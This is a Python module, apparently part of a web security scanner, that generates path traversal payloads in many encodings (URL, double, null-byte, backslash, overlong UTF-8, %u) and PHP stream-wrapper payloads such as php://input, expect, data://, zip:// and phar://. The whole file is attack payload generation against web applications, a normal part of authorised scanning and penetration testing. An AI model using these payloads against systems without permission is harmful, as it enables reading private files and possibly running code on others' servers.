from __future__ import annotations

from . import scan_settings
from .path_library import PHP_WRAPPERS


def _gen_traversal(path, max_depth=None, encodings=None):
    """Generate traversal payloads (up to 10 encoding variants per depth)."""
    if max_depth is None:
        max_depth = scan_settings.MAX_TRAVERSE
    if encodings is None:
        encodings = ["plain", "url", "double",
                     "null", "dotdot", "win"]
    results = []
    clean   = path.lstrip("/\\")

    for depth in range(0, max_depth + 1):
        prefix = "../" * depth

        if "plain" in encodings:
            results.append(
                (f"{prefix}{clean}", f"plain d={depth}"))

        if "url" in encodings:
            enc = prefix.replace("/", "%2F")
            results.append(
                (f"{enc}{clean}", f"url-enc d={depth}"))

        if "double" in encodings:
            enc = prefix.replace("../", "%2e%2e%2f")
            results.append(
                (f"{enc}{clean}", f"double-enc d={depth}"))

        if "null" in encodings and depth > 0:
            results.append(
                (f"{prefix}{clean}%00",
                 f"null-byte d={depth}"))
            results.append(
                (f"{prefix}{clean}%00.png",
                 f"null-ext d={depth}"))

        if "dotdot" in encodings and depth > 0:
            enc = prefix.replace("../", "....//")
            results.append(
                (f"{enc}{clean}", f"dotdot d={depth}"))

        if "win" in encodings and depth > 0:
            # Windows backslash + %5C encoding
            enc_bs = prefix.replace("/", "\\")
            clean_win = clean.replace("/", "\\")
            results.append(
                (f"{enc_bs}{clean_win}",
                 f"backslash d={depth}"))
            enc_5c = prefix.replace("/", "%5C")
            results.append(
                (f"{enc_5c}{clean}", f"%5C-enc d={depth}"))

        if "slash" in encodings and depth > 0:
            enc = prefix.replace("../", "..%2F")
            results.append(
                (f"{enc}{clean}", f"slash-enc d={depth}"))

        if "unicode" in encodings and depth > 0:
            # Overlong UTF-8 / unicode dots
            enc = prefix.replace("../", "..%c0%af")
            results.append(
                (f"{enc}{clean}", f"unicode-overlong d={depth}"))
            enc2 = prefix.replace("../", "%c0%ae%c0%ae/")
            results.append(
                (f"{enc2}{clean}", f"unicode-dot d={depth}"))

        if "mixed" in encodings and depth > 0:
            enc = prefix.replace("../", "..\\/")
            results.append(
                (f"{enc}{clean}", f"mixed-slash d={depth}"))
            enc = ("%2e%2e/" * depth) + clean
            results.append(
                (enc, f"mixed-dotenc d={depth}"))

        if "16bit" in encodings and depth > 0:
            enc = prefix.replace("../", "..%u002f")
            results.append(
                (f"{enc}{clean}", f"16bit-u002f d={depth}"))
            enc = prefix.replace("../", "%u002e%u002e%u002f")
            results.append(
                (enc + clean, f"16bit-full d={depth}"))

    return results


def _gen_wrappers(path):
    """Generate PHP stream-wrapper payloads for a given resource path."""
    results = []
    clean   = path.lstrip("/")
    for prefix, desc in PHP_WRAPPERS:
        if "input" in prefix or \
           "expect" in prefix or \
           "data://" in prefix:
            results.append((prefix, desc))
        elif "zip://" in prefix or \
             "phar://" in prefix:
            results.append(
                (f"{prefix}/tmp/test.zip#{clean}",
                 desc))
        else:
            results.append(
                (f"{prefix}{clean}", desc))
    return results
